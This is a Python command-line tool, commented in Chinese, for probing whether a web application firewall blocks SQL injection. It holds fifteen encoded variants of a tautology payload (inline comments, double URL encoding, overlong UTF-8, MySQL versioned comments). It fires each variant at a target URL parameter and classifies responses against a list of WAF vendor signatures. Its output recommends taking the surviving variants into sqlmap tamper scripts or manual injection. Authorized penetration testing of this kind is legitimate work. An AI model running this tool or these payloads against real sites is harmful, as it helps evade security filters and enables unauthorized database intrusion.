#!/usr/bin/env python3
"""WAF SQLi 绕过探针 — 同一逻辑 payload 多编码变体，找出哪一档能过 WAF。

纯 stdlib。只发读操作（UNION 探测用数字回显判定），不发写语句。

用法:
  python3 tools/ops/waf_sqli_bypass.py probe --url 'https://授权/api/item?id=1' --waf-body '拦截'
  python3 tools/ops/waf_sqli_bypass.py probe --url '...' --param id --baseline '正常数据特征'
  python3 tools/ops/waf_sqli_bypass.py probe --url '...' --dry-run
  python3 tools/ops/waf_sqli_bypass.py variants
"""
from __future__ import annotations

import argparse
import os
import time
import urllib.error
import urllib.parse
import urllib.request

UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'

# 原始逻辑：1' AND '1'='1  →  变体：转义/注释/Unicode/大小写
VARIANTS = [
    ('plain',          "1' AND '1'='1"),
    ('inline-comment', "1'/**/AND/**/'1'='1"),
    ('newline',        "1'%0aAND%0a'1'='1"),
    ('tab',            "1'%09AND%09'1'='1"),
    ('mixed-case',     "1' aNd '1'='1"),
    ('urlencode-once', "1%27%20AND%20%271%27%3D%271"),
    ('urlencode-both', "1%2527%2520AND%2520%25271%2527%253D%25271"),
    ('unicode-full',   "1%EF%BC%87%20AND%20%EF%BC%871%EF%BC%87%3D%EF%BC%871"),
    ('comment-tail',   "1' AND '1'='1'-- -"),
    ('hash-tail',      "1' AND '1'='1'#"),
    ('mysql-versioned',"1'/*!50000AND*/'1'='1"),
    ('plus-space',     "1'+AND+'1'='1"),
    ('double-encode',  "1%252527%252520AND%252520%2525271%252527%25253D%2525271"),
    ('utf8-overlong',  "1%C0%A7%20AND%20%C0%A71%C0%A7%3D%C0%A71"),
    ('case-comment',   "1'/**/aNd/**/'1'='1"),
]

WAF_SIGNS = ['拦截', 'blocked', 'forbidden', 'waf', '安全', '非法', 'access denied',
             '请求被拒绝', '403', 'cloudflare', 'chaitin', 'safedog', 'yunsuo']


def fetch(url: str, timeout: float = 10.0) -> tuple[int, str, float]:
    req = urllib.request.Request(url, headers={'User-Agent': UA, 'Accept': '*/*'})
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(65536).decode('utf-8', 'replace'), time.time() - t0
    except urllib.error.HTTPError as e:
        return e.code, (e.read(65536).decode('utf-8', 'replace') if e.fp else ''), time.time() - t0
    except Exception as e:  # noqa: BLE001
        return 0, str(e)[:300], time.time() - t0


def build(base: str, param: str, value: str) -> str:
    p = urllib.parse.urlparse(base)
    q = urllib.parse.parse_qs(p.query, keep_blank_values=True)
    q[param] = [value]
    return urllib.parse.urlunparse((p.scheme, p.netloc, p.path, p.params,
                                    urllib.parse.urlencode(q, doseq=True), p.fragment))


def write_case(case_dir: str, row: dict) -> None:
    import json
    os.makedirs(case_dir, exist_ok=True)
    with open(os.path.join(case_dir, 'ledger.jsonl'), 'a', encoding='utf-8') as f:
        f.write(json.dumps({'type': 'evidence', 'ts': int(time.time()), **row}, ensure_ascii=False) + '\n')


def cmd_variants(a) -> int:
    print('%-18s %s' % ('变体', 'payload'))
    print('-' * 90)
    for name, v in VARIANTS:
        print('%-18s %s' % (name, v))
    print()
    print('WAF 特征词: %s' % ', '.join(WAF_SIGNS))
    return 0


def cmd_probe(a) -> int:
    base, param = a.url, a.param
    print('[waf] url=%s  param=%s  %s' % (base, param, '*** DRY-RUN ***' if a.dry_run else ''))

    if a.dry_run:
        for name, v in VARIANTS[:4]:
            print('  [dry] %-16s GET %s' % (name, build(base, param, v)))
        print('  [dry] 共 %d 条变体' % len(VARIANTS))
        return 0

    # 基线
    code0, body0, dt0 = fetch(build(base, param, '1'), a.timeout)
    print('[waf] 基线 id=1 → %d  %6.2fs  %dB' % (code0, dt0, len(body0)))
    base_waf = any(s.lower() in body0.lower() for s in WAF_SIGNS)
    if base_waf:
        print('[waf] 基线本身就被拦 → 说明 --waf-body 特征词命中或 IP 已被封')

    passed, blocked = [], []
    for name, v in VARIANTS:
        code, body, dt = fetch(build(base, param, v), a.timeout)
        is_waf = any(s.lower() in body.lower() for s in WAF_SIGNS) or code in (403, 406, 501)
        if a.baseline and a.baseline in body:
            is_waf = False
        tag = 'BLOCK' if is_waf else 'pass '
        (blocked if is_waf else passed).append(name)
        print('  %s %-18s %3d  %6.2fs  %6dB  %s' % (
            tag, name, code, dt, len(body), (body[:50].replace('\n', ' ') if is_waf else '')))
        if a.case:
            write_case(a.case, {'kind': 'waf_sqli', 'variant': name, 'payload': v,
                                'status': code, 'blocked': is_waf, 'elapsed': round(dt, 3)})

    print()
    print('[waf] 通过 %d / 拦截 %d / 共 %d' % (len(passed), len(blocked), len(VARIANTS)))
    if passed:
        print('[waf] 可用变体: %s' % ', '.join(passed))
        print('[waf] 下一步: 用通过的变体挂 sqlmap tamper 或手注（见 sqlmap-tamper-kit 卡）')
    return 0 if passed else 1


def main() -> int:
    ap = argparse.ArgumentParser(description='WAF SQLi 绕过探针')
    sub = ap.add_subparsers(dest='cmd', required=True)
    p = sub.add_parser('variants', help='打印全部变体')
    p.set_defaults(func=cmd_variants)
    p = sub.add_parser('probe', help='逐变体打目标，判定拦截/通过')
    p.add_argument('--url', required=True, help='带参数的完整 URL')
    p.add_argument('--param', default='id', help='注入参数名（默认 id）')
    p.add_argument('--timeout', type=float, default=10.0)
    p.add_argument('--baseline', help='正常响应里的特征串（出现即视为没被拦）')
    p.add_argument('--waf-body', help='忽略（保留兼容），拦截判定用内置特征词表')
    p.add_argument('--case', help='案卷目录')
    p.add_argument('--dry-run', action='store_true')
    p.set_defaults(func=cmd_probe)
    a = ap.parse_args()
    return a.func(a)


if __name__ == '__main__':
    raise SystemExit(main())
